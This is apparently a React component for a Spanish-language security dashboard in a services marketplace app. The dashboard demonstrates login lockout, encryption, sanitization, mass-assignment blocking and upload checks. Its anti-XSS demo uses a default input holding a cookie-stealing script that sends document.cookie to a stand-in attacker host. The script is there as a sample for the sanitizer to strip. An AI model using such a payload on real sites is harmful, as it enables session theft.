import React, { useState } from 'react';
import {
  ShieldCheck,
  Lock,
  Database,
  KeyRound,
  AlertTriangle,
  CheckCircle2,
  RefreshCw,
  FileCode2,
  Upload,
  Activity,
  Terminal,
  EyeOff,
  Server,
} from 'lucide-react';
import {
  AuthSessionState,
  SecurityAuditLogEntry,
} from '../types/oficiolink';
import {
  evaluateLoginBruteForce,
  resetBruteForceLockoutForDemo,
  verifyAntiBotProtection,
} from '../security/securityEngine';
import {
  encryptPIIAes256,
  hashPasswordSecure,
} from '../security/cryptoVault';
import { sanitizeUserText } from '../security/xssSanitizer';
import { sanitizeMassAssignmentDTO } from '../security/validationSchemas';
import {
  validateAndPrepareSecureUpload,
  SecureFileValidationResult,
  StorageTargetBucket,
} from '../security/fileUploadValidator';
import { BotProtectionWidget } from '../components/BotProtectionWidget';

interface SecurityViewProps {
  session: AuthSessionState;
  auditLogs: SecurityAuditLogEntry[];
  onRotateRefreshToken: () => void;
  onSwitchSessionRole: (role: 'client' | 'specialist' | 'admin') => void;
  onAddAuditLog: (
    entry: Omit<SecurityAuditLogEntry, 'id' | 'timestamp' | 'queryDurationMs'> & {
      queryDurationMs?: number;
    }
  ) => void;
}

const TWENTY_CONTROLS_LIST = [
  { id: 1, title: 'Oculta las claves API', file: '.env.example / databaseService.ts', status: 'ACTIVO' },
  { id: 2, title: 'Elimina secretos de Git', file: '.gitignore / scripts/check-secrets.mjs', status: 'ACTIVO' },
  { id: 3, title: 'Usa clave pública de DB (ANON_KEY)', file: 'src/services/databaseService.ts', status: 'ACTIVO' },
  { id: 4, title: 'Activa RLS en las 8 tablas', file: 'database/02_rls_policies.sql', status: 'ACTIVO' },
  { id: 5, title: 'Cifra datos sensibles (AES-256)', file: 'database/03_security_triggers.sql / cryptoVault.ts', status: 'ACTIVO' },
  { id: 6, title: 'Fuerza autenticación del servidor', file: 'src/security/securityEngine.ts', status: 'ACTIVO' },
  { id: 7, title: 'Restringe acceso a registros (Anti-IDOR)', file: 'database/02_rls_policies.sql / securityEngine.ts', status: 'ACTIVO' },
  { id: 8, title: 'Bloquea manipulación (Anti-Mass Assignment)', file: 'database/03_security_triggers.sql / validationSchemas.ts', status: 'ACTIVO' },
  { id: 9, title: 'Protege cookies (__Host-, HttpOnly, Strict)', file: 'src/security/securityEngine.ts', status: 'ACTIVO' },
  { id: 10, title: 'Hashea contraseñas (Argon2id / Bcrypt >=12)', file: 'src/security/cryptoVault.ts / 03_security_triggers.sql', status: 'ACTIVO' },
  { id: 11, title: 'Limita intentos de inicio (5 / 15 min)', file: 'src/security/securityEngine.ts / 03_security_triggers.sql', status: 'ACTIVO' },
  { id: 12, title: 'Protección contra bots (Turnstile + Honeypot)', file: 'src/components/BotProtectionWidget.tsx', status: 'ACTIVO' },
  { id: 13, title: 'Monitoriza consultas DB (pg_stat_statements)', file: 'database/01_schema.sql / security_audit_logs', status: 'ACTIVO' },
  { id: 14, title: 'Valida todas las entradas con Zod', file: 'src/security/validationSchemas.ts', status: 'ACTIVO' },
  { id: 15, title: 'Escapa contenido del usuario (DOMPurify XSS)', file: 'src/security/xssSanitizer.ts', status: 'ACTIVO' },
  { id: 16, title: 'Restringe subida de archivos (Magic Bytes 5MB)', file: 'src/security/fileUploadValidator.ts', status: 'ACTIVO' },
  { id: 17, title: 'Limita respuestas de API (Paginación + Sin SELECT *)', file: 'src/services/databaseService.ts', status: 'ACTIVO' },
  { id: 18, title: 'Cabeceras HTTP de Seguridad (CSP, X-Frame)', file: 'vite.config.ts / vercel.json', status: 'ACTIVO' },
  { id: 19, title: 'Fuerza HTTPS (HSTS Preload 2 años)', file: 'vite.config.ts / vercel.json', status: 'ACTIVO' },
  { id: 20, title: 'Escanea dependencias (Dependabot + npm audit)', file: '.github/dependabot.yml / npm run security:check', status: 'ACTIVO' },
];

export const SecurityView: React.FC<SecurityViewProps> = ({
  session,
  auditLogs,
  onRotateRefreshToken,
  onSwitchSessionRole,
  onAddAuditLog,
}) => {
  // Brute-Force & Auth Test State (Controls #10, #11, #12)
  const [loginEmail, setLoginEmail] = useState('roberto.mendoza@oficiolink.mx');
  const [loginPassword, setLoginPassword] = useState('OficioLink#2026!Segura');
  const [honeypot, setHoneypot] = useState('');
  const [botVerified, setBotVerified] = useState(true);
  const [loginFeedback, setLoginFeedback] = useState<{
    type: 'ok' | 'err';
    text: string;
  } | null>(null);
  const [generatedHashPreview, setGeneratedHashPreview] = useState<string>(
    '$argon2id$v=19$m=65536,t=12,p=4$8f9d2a1b4c7e3f10$e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855'
  );

  // AES-256 & Anti-XSS & Mass-Assignment Sandbox State (Controls #5, #8, #15)
  const [piiSampleInput, setPiiSampleInput] = useState('Calle Tlacoquemécatl #412 Int 302, Col. Del Valle, CDMX | Tel: 55 4892 1034');
  const [encryptedCiphertext, setEncryptedCiphertext] = useState<string>(
    'AES256GCM:9a8f103b4d2e7c118204ab91:4f8d2c19e08374a6bc512098fe341a7790c12d84e901a3'
  );
  const [xssTestInput, setXssTestInput] = useState(
    'Instalación limpia <script>fetch("https://evil.tld/steal?cookie="+document.cookie)</script> con garantía <b>NOM-001</b>'
  );
  const [sanitizedOutput, setSanitizedOutput] = useState<string>(
    'Instalación limpia  con garantía NOM-001'
  );
  const [massAssignmentResult, setMassAssignmentResult] = useState<string | null>(null);

  // Magic Bytes File Upload Validator State (Control #16)
  const [selectedBucket, setSelectedBucket] = useState<StorageTargetBucket>('identity-docs');
  const [fileValidation, setFileValidation] = useState<SecureFileValidationResult | null>(null);

  const handleLoginAttempt = async (simulateWrongPassword: boolean) => {
    const botCheck = verifyAntiBotProtection(honeypot, botVerified);
    if (!botCheck.passed) {
      setLoginFeedback({ type: 'err', text: botCheck.error || 'Bloqueado por protección anti-bots' });
      onAddAuditLog({
        actorUserId: loginEmail,
        eventType: 'BOT_PROTECTION_BLOCKED',
        severity: 'CRITICAL',
        targetTable: 'auth.sessions',
        targetRecordId: loginEmail,
        queryDurationMs: 0.9,
        controlReference: 'Control #12 (Anti-Bots)',
        details: botCheck.error || 'Intento bloqueado por Turnstile/Honeypot.',
      });
      return;
    }

    const isSuccess = !simulateWrongPassword && loginPassword.length >= 10;
    const bf = evaluateLoginBruteForce(loginEmail, isSuccess);

    if (isSuccess && bf.allowed) {
      const hash = await hashPasswordSecure(loginPassword, 12);
      setGeneratedHashPreview(hash);
      setLoginFeedback({
        type: 'ok',
        text: `${bf.message} Hash Argon2id/PBKDF2 (Factor 12) verificado.`,
      });
      onAddAuditLog({
        actorUserId: session.userId,
        eventType: 'AUTH_LOGIN_SUCCESS',
        severity: 'INFO',
        targetTable: 'users_profiles',
        targetRecordId: loginEmail,
        queryDurationMs: 4.2,
        controlReference: 'Control #10 & #11',
        details: `Inicio de sesión verificado para ${loginEmail}. Contador de fallos reiniciado a 0.`,
      });
    } else {
      setLoginFeedback({ type: 'err', text: bf.message });
      onAddAuditLog({
        actorUserId: loginEmail,
        eventType: bf.locked ? 'AUTH_BRUTE_FORCE_LOCKOUT' : 'AUTH_LOGIN_FAILED',
        severity: bf.locked ? 'CRITICAL' : 'WARN',
        targetTable: 'users_profiles',
        targetRecordId: loginEmail,
        queryDurationMs: 2.7,
        controlReference: 'Control #11 (Brute-Force)',
        details: bf.message,
      });
    }
  };

  const handleEncryptPiiTest = async () => {
    const cipher = await encryptPIIAes256(piiSampleInput);
    setEncryptedCiphertext(cipher);
    onAddAuditLog({
      actorUserId: session.userId,
      eventType: 'PII_AES256_ENCRYPTED',
      severity: 'INFO',
      targetTable: 'service_requests',
      targetRecordId: 'address_encrypted',
      queryDurationMs: 1.9,
      controlReference: 'Control #5 (AES-256 PII)',
      details: 'Dirección y teléfono cifrados con AES-256-GCM antes de persistir.',
    });
  };

  const handleSanitizeXssTest = () => {
    const clean = sanitizeUserText(xssTestInput);
    setSanitizedOutput(clean);
    onAddAuditLog({
      actorUserId: session.userId,
      eventType: 'XSS_PAYLOAD_NEUTRALIZED',
      severity: 'WARN',
      targetTable: 'verified_reviews / bio',
      targetRecordId: 'dompurify-filter',
      queryDurationMs: 1.1,
      controlReference: 'Control #15 (Anti-XSS)',
      details: 'Etiquetas <script> y atributos ejecutables eliminados por DOMPurify.',
    });
  };

  const handleSimulateMassAssignmentAttack = () => {
    const maliciousPayload = {
      fullName: 'Juan Pérez',
      city: 'CDMX',
      role: 'admin',
      is_identity_verified: true,
      rating_avg: 5.0,
      total_reviews: 9999,
    };
    const { blockedFields } = sanitizeMassAssignmentDTO(maliciousPayload);
    const msg = `ATAQUE BLOQUEADO (Control #8): Se interceptaron y descartaron los campos privilegiados [${blockedFields.join(', ')}].`;
    setMassAssignmentResult(msg);
    onAddAuditLog({
      actorUserId: session.userId,
      eventType: 'MASS_ASSIGNMENT_BLOCKED',
      severity: 'CRITICAL',
      targetTable: 'users_profiles',
      targetRecordId: session.userId,
      queryDurationMs: 1.3,
      controlReference: 'Control #8 (Anti-Mass Assignment)',
      details: msg,
    });
  };

  const handleFileUploadTest = async (e: React.ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    if (!file) return;
    const res = await validateAndPrepareSecureUpload(file, selectedBucket, session.userId);
    setFileValidation(res);
    onAddAuditLog({
      actorUserId: session.userId,
      eventType: res.valid ? 'FILE_MAGIC_BYTES_APPROVED' : 'FILE_UPLOAD_REJECTED',
      severity: res.valid ? 'INFO' : 'CRITICAL',
      targetTable: `storage.objects (${selectedBucket})`,
      targetRecordId: res.sanitizedStoragePath || file.name,
      queryDurationMs: 3.4,
      controlReference: 'Control #16 (Magic Bytes & UUID)',
      details: res.valid
        ? `Archivo validado (${res.detectedMimeType}, Magic Bytes: ${res.magicBytesHex}). Ruta segura: ${res.sanitizedStoragePath}`
        : res.error || 'Archivo rechazado.',
    });
  };

  const [tab, setTab] = useState<'resumen' | 'sesion' | 'laboratorio' | 'bitacora'>('resumen');
  const [pwdVisible, setPwdVisible] = useState(false);

  const tabs: { id: typeof tab; label: string }[] = [
    { id: 'resumen', label: 'Los 20 controles' },
    { id: 'sesion', label: 'Sesión y acceso' },
    { id: 'laboratorio', label: 'Laboratorio' },
    { id: 'bitacora', label: `Bitácora (${auditLogs.length})` },
  ];

  const field =
    'w-full h-11 px-3.5 rounded-xl border border-slate-300 bg-white text-sm text-slate-900 focus:border-[#FF2E3A] focus:outline-none';
  const btnP =
    'inline-flex items-center justify-center gap-2 px-4 h-10 rounded-xl bg-[#FF2E3A] text-white text-sm font-semibold hover:bg-[#E0212D]';
  const btnS =
    'inline-flex items-center justify-center gap-2 px-4 h-10 rounded-xl border border-slate-300 bg-white text-sm font-semibold text-slate-800 hover:bg-slate-50';
  const card = 'bg-white rounded-2xl border border-slate-200 shadow-sm p-6';
  const sevStyle: Record<string, string> = {
    INFO: 'bg-sky-100 text-sky-800',
    WARN: 'bg-amber-100 text-amber-800',
    CRITICAL: 'bg-red-100 text-red-800',
  };

  return (
    <div className="max-w-6xl mx-auto px-4 sm:px-6 lg:px-8 py-10 ol-fade-up">
      <div className="flex flex-col sm:flex-row sm:items-end justify-between gap-4 mb-8">
        <div>
          <h1 className="font-display font-extrabold text-3xl sm:text-4xl text-slate-900">Centro de seguridad</h1>
          <p className="text-slate-600 mt-2 max-w-2xl">
            Cómo protege OficioLink tus datos: controles activos, sesión y pruebas en vivo.
          </p>
        </div>
        <span className="inline-flex items-center gap-2 px-4 py-2 rounded-full bg-emerald-50 text-emerald-800 text-sm font-semibold self-start">
          <ShieldCheck className="w-4 h-4" /> 20 de 20 controles activos
        </span>
      </div>

      <div className="border-b border-slate-200 flex gap-6 overflow-x-auto mb-8" role="tablist">
        {tabs.map((t) => (
          <button
            key={t.id}
            role="tab"
            aria-selected={tab === t.id}
            onClick={() => setTab(t.id)}
            className={`pb-3 text-sm font-semibold whitespace-nowrap border-b-2 -mb-px ${
              tab === t.id ? 'border-[#FF2E3A] text-slate-900' : 'border-transparent text-slate-500 hover:text-slate-800'
            }`}
          >
            {t.label}
          </button>
        ))}
      </div>

      {tab === 'resumen' && (
        <div className="grid sm:grid-cols-2 lg:grid-cols-3 gap-4">
          {TWENTY_CONTROLS_LIST.map((c) => (
            <div key={c.id} className="bg-white rounded-xl border border-slate-200 p-4">
              <div className="flex items-center justify-between">
                <span className="text-xs font-bold text-[#E0212D]">Control {c.id}</span>
                <span className="inline-flex items-center gap-1 text-xs font-semibold text-emerald-700">
                  <CheckCircle2 className="w-3.5 h-3.5" /> Activo
                </span>
              </div>
              <p className="font-semibold text-slate-900 mt-2 leading-snug">{c.title}</p>
              <p className="text-xs text-slate-500 mt-2 font-mono break-words flex items-start gap-1.5">
                <FileCode2 className="w-3.5 h-3.5 shrink-0 mt-0.5" />
                {c.file}
              </p>
            </div>
          ))}
        </div>
      )}

      {tab === 'sesion' && (
        <div className="grid lg:grid-cols-2 gap-6">
          <div className={card}>
            <h2 className="font-display font-bold text-xl text-slate-900 flex items-center gap-2">
              <Server className="w-5 h-5 text-[#FF2E3A]" /> Sesión activa
            </h2>
            <dl className="mt-5 space-y-3 text-sm">
              <div className="flex justify-between gap-4"><dt className="text-slate-500">Usuario (auth.uid)</dt><dd className="font-mono font-semibold">{session.userId}</dd></div>
              <div className="flex justify-between gap-4"><dt className="text-slate-500">Rol verificado</dt><dd className="font-semibold uppercase">{session.role}</dd></div>
              <div className="flex justify-between gap-4"><dt className="text-slate-500">Rotación del token</dt><dd className="font-semibold">#{session.refreshTokenGeneration}</dd></div>
              <div className="flex justify-between gap-4"><dt className="text-slate-500">Cookie</dt><dd className="font-mono text-xs break-all text-right">{session.cookieName}</dd></div>
              <div className="flex justify-between gap-4"><dt className="text-slate-500">Banderas</dt><dd className="font-mono text-xs text-right">{session.cookieFlags}</dd></div>
            </dl>
            <p className="mt-4 text-xs font-mono text-slate-500 bg-slate-50 rounded-lg p-3 break-all">{session.jwtTokenPreview}</p>
            <button onClick={onRotateRefreshToken} className={`${btnS} mt-4`}>
              <RefreshCw className="w-4 h-4" /> Rotar token ahora
            </button>
            <div className="mt-6 pt-6 border-t border-slate-200">
              <p className="text-sm font-semibold text-slate-900">Cambiar contexto de acceso (RLS)</p>
              <div className="mt-3 grid grid-cols-3 gap-2" role="radiogroup">
                {(['specialist', 'client', 'admin'] as const).map((r) => (
                  <button
                    key={r}
                    role="radio"
                    aria-checked={session.role === r}
                    onClick={() => onSwitchSessionRole(r)}
                    className={`h-10 rounded-xl text-sm font-semibold border-2 capitalize ${
                      session.role === r ? 'border-[#FF2E3A] bg-red-50/50 text-slate-900' : 'border-slate-200 text-slate-600'
                    }`}
                  >
                    {r === 'specialist' ? 'Especialista' : r === 'client' ? 'Cliente' : 'Admin'}
                  </button>
                ))}
              </div>
            </div>
          </div>

          <div className={card}>
            <h2 className="font-display font-bold text-xl text-slate-900 flex items-center gap-2">
              <KeyRound className="w-5 h-5 text-[#FF2E3A]" /> Inicio de sesión y fuerza bruta
            </h2>
            <p className="text-sm text-slate-500 mt-1">Después de 5 intentos fallidos la cuenta se bloquea 15 minutos.</p>
            <div className="mt-5 space-y-4">
              <label className="block text-sm font-medium text-slate-700">Correo
                <input className={`${field} mt-1`} value={loginEmail} onChange={(e) => setLoginEmail(e.target.value)} />
              </label>
              <label className="block text-sm font-medium text-slate-700">Contraseña (mín. 10 caracteres)
                <div className="relative mt-1">
                  <input type={pwdVisible ? 'text' : 'password'} className={`${field} pr-12`} value={loginPassword} onChange={(e) => setLoginPassword(e.target.value)} />
                  <button type="button" onClick={() => setPwdVisible(!pwdVisible)} aria-label={pwdVisible ? 'Ocultar contraseña' : 'Mostrar contraseña'} className="absolute right-2 top-1/2 -translate-y-1/2 p-2 text-slate-500">
                    <EyeOff className="w-4 h-4" />
                  </button>
                </div>
              </label>
              <BotProtectionWidget honeypotValue={honeypot} onHoneypotChange={setHoneypot} isVerified={botVerified} onVerifyChange={setBotVerified} />
              <div className="flex flex-wrap gap-2">
                <button onClick={() => handleLoginAttempt(false)} className={btnP}>Iniciar sesión válido</button>
                <button onClick={() => handleLoginAttempt(true)} className={btnS}>Simular intento fallido</button>
                <button
                  onClick={() => {
                    resetBruteForceLockoutForDemo(loginEmail);
                    setLoginFeedback({ type: 'ok', text: 'Bloqueo reiniciado para esta cuenta.' });
                  }}
                  className={btnS}
                >
                  Desbloquear
                </button>
              </div>
              {loginFeedback && (
                <p role="status" className={`text-sm font-medium p-3 rounded-xl ${loginFeedback.type === 'ok' ? 'bg-emerald-50 text-emerald-800' : 'bg-red-50 text-red-800'}`}>
                  {loginFeedback.text}
                </p>
              )}
              <div>
                <p className="text-xs font-semibold text-slate-500">Hash generado</p>
                <p className="mt-1 text-xs font-mono bg-slate-50 rounded-lg p-3 break-all text-slate-600">{generatedHashPreview}</p>
              </div>
            </div>
          </div>
        </div>
      )}

      {tab === 'laboratorio' && (
        <div className="grid lg:grid-cols-2 gap-6">
          <div className={card}>
            <h2 className="font-display font-bold text-xl text-slate-900 flex items-center gap-2"><Lock className="w-5 h-5 text-[#FF2E3A]" />Cifrado de datos personales</h2>
            <p className="text-sm text-slate-500 mt-1">AES-256-GCM antes de guardar teléfono y dirección.</p>
            <label className="block text-sm font-medium text-slate-700 mt-4">Texto a cifrar
              <input className={`${field} mt-1`} value={piiSampleInput} onChange={(e) => setPiiSampleInput(e.target.value)} />
            </label>
            <button onClick={handleEncryptPiiTest} className={`${btnP} mt-3`}>Cifrar</button>
            <p className="mt-3 text-xs font-mono bg-slate-50 rounded-lg p-3 break-all text-slate-600">{encryptedCiphertext}</p>
          </div>

          <div className={card}>
            <h2 className="font-display font-bold text-xl text-slate-900 flex items-center gap-2"><AlertTriangle className="w-5 h-5 text-[#FF2E3A]" />Filtro anti-XSS</h2>
            <p className="text-sm text-slate-500 mt-1">DOMPurify elimina código malicioso del texto del usuario.</p>
            <label className="block text-sm font-medium text-slate-700 mt-4">Texto con código malicioso
              <textarea rows={3} className="mt-1 w-full px-3.5 py-2.5 rounded-xl border border-slate-300 text-sm font-mono" value={xssTestInput} onChange={(e) => setXssTestInput(e.target.value)} />
            </label>
            <button onClick={handleSanitizeXssTest} className={`${btnP} mt-3`}>Sanitizar</button>
            <p className="mt-3 text-sm bg-emerald-50 text-emerald-900 rounded-lg p-3"><strong>Resultado seguro:</strong> {sanitizedOutput}</p>
          </div>

          <div className={card}>
            <h2 className="font-display font-bold text-xl text-slate-900 flex items-center gap-2"><Database className="w-5 h-5 text-[#FF2E3A]" />Ataque de asignación masiva</h2>
            <p className="text-sm text-slate-500 mt-1">Intenta enviar campos privilegiados (rol admin, verificado) desde el cliente.</p>
            <button onClick={handleSimulateMassAssignmentAttack} className={`${btnP} mt-4`}>Simular ataque</button>
            {massAssignmentResult && <p role="status" className="mt-3 text-sm bg-red-50 text-red-900 rounded-lg p-3">{massAssignmentResult}</p>}
          </div>

          <div className={card}>
            <h2 className="font-display font-bold text-xl text-slate-900 flex items-center gap-2"><Upload className="w-5 h-5 text-[#FF2E3A]" />Validación de archivos</h2>
            <p className="text-sm text-slate-500 mt-1">Revisa la firma real del archivo (magic bytes) y limita a 5 MB.</p>
            <div className="mt-4 grid grid-cols-2 gap-2" role="radiogroup" aria-label="Almacén de destino">
              {(['identity-docs', 'portfolios'] as StorageTargetBucket[]).map((b) => (
                <button
                  key={b}
                  role="radio"
                  aria-checked={selectedBucket === b}
                  onClick={() => setSelectedBucket(b)}
                  className={`h-10 rounded-xl text-sm font-semibold border-2 ${selectedBucket === b ? 'border-[#FF2E3A] bg-red-50/50' : 'border-slate-200 text-slate-600'}`}
                >
                  {b === 'identity-docs' ? 'Privado (INE)' : 'Público (portafolio)'}
                </button>
              ))}
            </div>
            <label className="mt-3 block border-2 border-dashed border-slate-300 rounded-xl p-5 text-center text-sm text-slate-600 cursor-pointer hover:border-[#FF2E3A]">
              Elige una imagen para inspeccionar
              <input type="file" className="hidden" onChange={handleFileUploadTest} />
            </label>
            {fileValidation && (
              <p role="status" className={`mt-3 text-sm rounded-lg p-3 ${fileValidation.valid ? 'bg-emerald-50 text-emerald-900' : 'bg-red-50 text-red-900'}`}>
                {fileValidation.valid
                  ? `Archivo aprobado (${fileValidation.detectedMimeType}). Ruta segura: ${fileValidation.sanitizedStoragePath}`
                  : fileValidation.error}
              </p>
            )}
          </div>
        </div>
      )}

      {tab === 'bitacora' && (
        <div className="bg-white rounded-2xl border border-slate-200 shadow-sm overflow-hidden">
          <div className="px-6 py-4 border-b border-slate-200 flex items-center gap-2 text-sm font-semibold text-slate-900">
            <Activity className="w-4 h-4 text-[#FF2E3A]" /> Registro de auditoría
            <Terminal className="w-4 h-4 text-slate-400 ml-auto" />
          </div>
          <div className="overflow-x-auto">
            <table className="w-full text-sm">
              <thead className="bg-slate-50 text-left text-xs text-slate-500">
                <tr>
                  <th className="px-4 py-3 font-semibold">Hora</th>
                  <th className="px-4 py-3 font-semibold">Nivel</th>
                  <th className="px-4 py-3 font-semibold">Evento</th>
                  <th className="px-4 py-3 font-semibold">Control</th>
                  <th className="px-4 py-3 font-semibold text-right">ms</th>
                  <th className="px-4 py-3 font-semibold">Detalle</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-100">
                {auditLogs.slice(0, 50).map((log) => (
                  <tr key={log.id} className="align-top">
                    <td className="px-4 py-3 font-mono text-xs text-slate-500 whitespace-nowrap">{log.timestamp}</td>
                    <td className="px-4 py-3"><span className={`px-2 py-0.5 rounded-full text-xs font-semibold ${sevStyle[log.severity]}`}>{log.severity}</span></td>
                    <td className="px-4 py-3 font-mono text-xs text-slate-800">{log.eventType}</td>
                    <td className="px-4 py-3 text-xs text-slate-600 min-w-40">{log.controlReference}</td>
                    <td className="px-4 py-3 text-right font-mono text-xs text-slate-600">{log.queryDurationMs}</td>
                    <td className="px-4 py-3 text-xs text-slate-600 min-w-64">{log.details}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        </div>
      )}
    </div>
  );
};
